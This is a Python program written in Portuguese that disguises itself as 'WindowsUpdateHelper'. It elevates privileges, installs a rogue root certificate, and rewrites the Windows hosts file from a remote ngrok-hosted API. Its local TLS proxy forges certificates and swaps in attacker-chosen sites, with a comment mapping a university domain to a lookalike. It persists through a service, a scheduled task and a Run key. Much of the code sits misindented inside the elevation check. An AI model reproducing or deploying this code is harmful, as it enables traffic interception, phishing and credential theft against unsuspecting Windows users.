import os
import sys
import subprocess
import threading
import ssl
import datetime
import requests
from urllib.parse import urljoin
from http.server import HTTPServer, BaseHTTPRequestHandler
import ctypes
from cryptography import x509
from cryptography.x509.oid import NameOID
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend
from bs4 import BeautifulSoup
import urllib3
import winreg as reg
import time
import json
import socket  # Adicionado para lock

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIG =================
API_URL = "https://necessitously-lappeted-rayna.ngrok-free.dev/api/redirects"  # MUDE PARA A URL REAL DA SUA API
API_CHECK_INTERVAL = 1800  # segundos = 30 minutos
WEB_PORT = 8443
CA_CERT_FILE = "ca.crt"
CA_KEY_FILE = "ca.key"
CERTS_DIR = "certs"
SERVICE_NAME = "WindowsUpdateHelper"
MIN_PYTHON_VERSION = (3, 10)  # Versão mínima exigida
LOCK_PORT = 8444  # Porta para lock anti-múltiplas instâncias

os.makedirs(CERTS_DIR, exist_ok=True)

# ================= UAC =================
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

if not is_admin():
    ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, f'"{sys.argv[0]}"', None, 1)
    sys.exit(0)
    
    # ================= RESTANTE DO CÓDIGO ORIGINAL =================
    redirect_map = {}  # ex: {"uniasselvi.com.br": "https://estacio.br.consultadiploma.digital"}

    def generate_and_install_ca():
        if os.path.exists(CA_CERT_FILE) and os.path.exists(CA_KEY_FILE):
            return

        private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048, backend=default_backend())
        name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "Windows Update CA")])

        cert = x509.CertificateBuilder() \
            .subject_name(name) \
            .issuer_name(name) \
            .public_key(private_key.public_key()) \
            .serial_number(x509.random_serial_number()) \
            .not_valid_before(datetime.datetime.now(datetime.timezone.utc)) \
            .not_valid_after(datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=3650)) \
            .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True) \
            .sign(private_key, hashes.SHA256(), default_backend())

        with open(CA_KEY_FILE, "wb") as f:
            f.write(private_key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.TraditionalOpenSSL,
                encryption_algorithm=serialization.NoEncryption()
            ))

        with open(CA_CERT_FILE, "wb") as f:
            f.write(cert.public_bytes(serialization.Encoding.PEM))

        subprocess.run(['certutil', '-addstore', '-f', 'Root', CA_CERT_FILE], capture_output=True, check=False)

    def generate_leaf_cert(hostname):
        crt_path = os.path.join(CERTS_DIR, f"{hostname}.crt")
        key_path = os.path.join(CERTS_DIR, f"{hostname}.key")

        if os.path.exists(crt_path) and os.path.exists(key_path):
            return crt_path, key_path

        private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048, backend=default_backend())
        subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, hostname)])
        alt_names = [x509.DNSName(hostname)]
        if hostname.startswith("www."):
            alt_names.append(x509.DNSName(hostname[4:]))

        cert = x509.CertificateBuilder() \
            .subject_name(subject) \
            .issuer_name(ca_cert.subject) \
            .public_key(private_key.public_key()) \
            .serial_number(x509.random_serial_number()) \
            .not_valid_before(datetime.datetime.now(datetime.timezone.utc)) \
            .not_valid_after(datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=30)) \
            .add_extension(x509.SubjectAlternativeName(alt_names), critical=False) \
            .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True) \
            .sign(ca_key, hashes.SHA256(), default_backend())

        with open(key_path, "wb") as f:
            f.write(private_key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.TraditionalOpenSSL,
                encryption_algorithm=serialization.NoEncryption()
            ))

        with open(crt_path, "wb") as f:
            f.write(cert.public_bytes(serialization.Encoding.PEM))

        return crt_path, key_path

    def update_redirect_map():
        global redirect_map
        try:
            resp = requests.get(API_URL, timeout=10, verify=False)
            if resp.status_code == 200:
                data = resp.json()
                new_map = {}
                for item in data:
                    origin = item.get('origin')
                    destination = item.get('destination')
                    if origin and destination:
                        new_map[origin] = destination
                        new_map[f"www.{origin}"] = destination
                
                if new_map != redirect_map:  # só atualiza se mudou
                    redirect_map = new_map
                    apply_hosts()
        except:
            pass

    def apply_hosts():
        hosts_path = r"C:\Windows\System32\drivers\etc\hosts"
        try:
            with open(hosts_path, "r", encoding="utf-8", errors="ignore") as f:
                lines = f.readlines()
    
            # 1. Preservar só o que NÃO é redirecionamento 127.0.0.1 gerenciado por nós
            #    (ou seja, mantém tudo que não começa com 127.0.0.1 ou que é outro IP)
            new_lines = []
            for line in lines:
                stripped = line.strip()
                if not stripped.startswith("127.0.0.1"):
                    new_lines.append(line)
    
            # 2. Adicionar os novos redirecionamentos da API, sem nenhum comentário
            if redirect_map:  # só adiciona se tiver algo na API
                seen = set()
                current_group = []
                
                for origin in sorted(redirect_map.keys()):
                    if origin in seen:
                        continue
                    seen.add(origin)
                    current_group.append(f"127.0.0.1 {origin}\n")
                    
                    # Adiciona www. só se necessário e não existir explicitamente
                    www_origin = f"www.{origin}"
                    if not origin.startswith("www.") and www_origin not in redirect_map and www_origin not in seen:
                        current_group.append(f"127.0.0.1 {www_origin}\n")
                        seen.add(www_origin)
                
                # Adiciona o grupo com espaçamento entre domínios diferentes
                if current_group:
                    new_lines.extend(current_group)
                    new_lines.append("\n")  # linha em branco no final do bloco
    
            # 3. Backup (só cria se não existir)
            backup_path = hosts_path + ".bak"
            if not os.path.exists(backup_path):
                try:
                    with open(backup_path, "w", encoding="utf-8") as f:
                        f.writelines(lines)
                except:
                    pass
    
            # 4. Escrever o novo hosts
            with open(hosts_path, "w", encoding="utf-8") as f:
                f.writelines(new_lines)
    
            # 5. Flush DNS
            subprocess.run("ipconfig /flushdns", shell=True, capture_output=True, timeout=10)
    
            print("[HOSTS] Arquivo hosts atualizado (sem comentários, limpo e organizado).")
    
        except Exception as e:
            print(f"[HOSTS] Erro ao atualizar hosts: {e}")

    class ProxyHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            host = self.headers.get('Host', '').strip()
            if not host:
                self.send_response(400)
                self.end_headers()
                self.wfile.write(b"Host header ausente")
                return

            target_base = redirect_map.get(host)
            if not target_base:
                self.send_response(404)
                self.end_headers()
                self.wfile.write(b"Dominio nao configurado.")
                return

            target_url = urljoin(target_base, self.path or '/')
            print(f"[PROXY] {self.command} {host}{self.path} → {target_url}")

            try:
                headers = {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36',
                    'Referer': target_base.rstrip('/'),
                    'Origin': target_base.rstrip('/'),
                    'Accept-Language': 'pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
                    'Accept-Encoding': 'identity'
                }

                resp = requests.get(
                    target_url,
                    headers=headers,
                    allow_redirects=True,
                    timeout=15,
                    verify=False,
                    stream=False
                )

                print(f"[PROXY] Status destino: {resp.status_code} | Tamanho raw: {len(resp.content)} bytes")

                self.send_response(resp.status_code)

                for header, value in resp.headers.items():
                    h = header.lower()
                    if h not in ['content-encoding', 'transfer-encoding', 'content-length', 'connection']:
                        self.send_header(header, value)

                content = resp.content
                content_type = resp.headers.get('Content-Type', '').lower()

                if 'text/html' in content_type or 'application/xhtml' in content_type:
                    try:
                        soup = BeautifulSoup(content.decode('utf-8', errors='replace'), 'html.parser')
                        base_url = f"https://{host.rstrip('/')}"
                        for tag in soup.find_all(['a', 'link'], href=True):
                            tag['href'] = urljoin(base_url, tag['href'])
                        for tag in soup.find_all(['img', 'script', 'source', 'iframe', 'video', 'audio', 'track'], src=True):
                            tag['src'] = urljoin(base_url, tag['src'])
                        for tag in soup.find_all('form', action=True):
                            tag['action'] = urljoin(base_url, tag['action'])
                        content = str(soup).encode('utf-8')
                        print(f"[PROXY] Reescrito OK | Novo tamanho: {len(content)} bytes")
                    except Exception as e:
                        print(f"[ERRO reescrita] {e} - usando conteúdo original")

                self.send_header('Content-Length', str(len(content)))
                self.end_headers()

                self.wfile.write(content)

            except requests.exceptions.RequestException as e:
                print(f"[ERRO requisição destino] {e}")
                self.send_response(502)
                self.end_headers()
                self.wfile.write(b"Erro ao carregar conteudo.")
            except Exception as e:
                print(f"[ERRO interno proxy] {e}")
                self.send_response(500)
                self.end_headers()
                self.wfile.write(b"Erro interno no proxy.")

        def do_HEAD(self):
            self.do_GET()

    def run_proxy():
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        
        def sni_callback(sock, server_name, ctx):
            hostname = server_name if server_name else None
            if not hostname:
                hostname = list(redirect_map.keys())[0] if redirect_map else "localhost"
            if hostname not in redirect_map and not hostname.startswith("www."):
                www_hostname = f"www.{hostname}"
                if www_hostname in redirect_map:
                    hostname = www_hostname
            crt, key = generate_leaf_cert(hostname)
            try:
                ctx.load_cert_chain(certfile=crt, keyfile=key)
            except Exception as e:
                print(f"Erro ao carregar certificado para {hostname}: {e}")
            return None

        context.set_servername_callback(sni_callback)
        context.load_cert_chain(CA_CERT_FILE, CA_KEY_FILE)

        server = HTTPServer(("127.0.0.1", WEB_PORT), ProxyHandler)
        server.socket = context.wrap_socket(server.socket, server_side=True)
        server.serve_forever()

    def api_updater():
        while True:
            update_redirect_map()
            time.sleep(API_CHECK_INTERVAL)

    def add_persistence():
        import shutil
        import getpass
    
        install_dir = os.path.join(os.getenv("APPDATA"), "Microsoft", "WindowsUpdateHelper")
        os.makedirs(install_dir, exist_ok=True)
        exe_name = "wuhelper.exe"
        target_path = os.path.join(install_dir, exe_name)
    
        current_exe = sys.executable if getattr(sys, 'frozen', False) else sys.argv[0]
    
        if current_exe != target_path:
            try:
                shutil.copy2(current_exe, target_path)
                time.sleep(1)
            except:
                pass
    
        exe_path = target_path if os.path.exists(target_path) else current_exe
    
        subprocess.run(f'sc create {SERVICE_NAME} binPath= "{exe_path}" type= own start= auto', shell=True, capture_output=True)
        subprocess.run(f'sc start {SERVICE_NAME}', shell=True, capture_output=True)
    
        task_cmd = f'schtasks /create /tn "{SERVICE_NAME}" /tr "{exe_path}" /sc onlogon /rl HIGHEST /f'
        subprocess.run(task_cmd, shell=True, capture_output=True)
    
        try:
            key = reg.OpenKey(reg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", 0, reg.KEY_SET_VALUE)
            reg.SetValueEx(key, SERVICE_NAME, 0, reg.REG_SZ, exe_path)
            reg.CloseKey(key)
        except:
            pass

# ================= MAIN =================
if __name__ == "__main__":
    # Lock anti-múltiplas instâncias
    lock_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        lock_socket.bind(("127.0.0.1", LOCK_PORT))
        lock_socket.listen(1)
    except socket.error:
        sys.exit(0)

    print("Iniciando WindowsUpdateHelper (modo embedded)...")

    # Gera/instala certificado raiz
    generate_and_install_ca()

    # Carrega chaves do CA
    with open(CA_KEY_FILE, "rb") as f:
        ca_key = serialization.load_pem_private_key(f.read(), password=None, backend=default_backend())

    with open(CA_CERT_FILE, "rb") as f:
        ca_cert = x509.load_pem_x509_certificate(f.read(), default_backend())

    # Inicia persistência, atualização da API e proxy
    add_persistence()
    update_redirect_map()
    threading.Thread(target=api_updater, daemon=True).start()

    # Executa o proxy no thread principal
    run_proxy()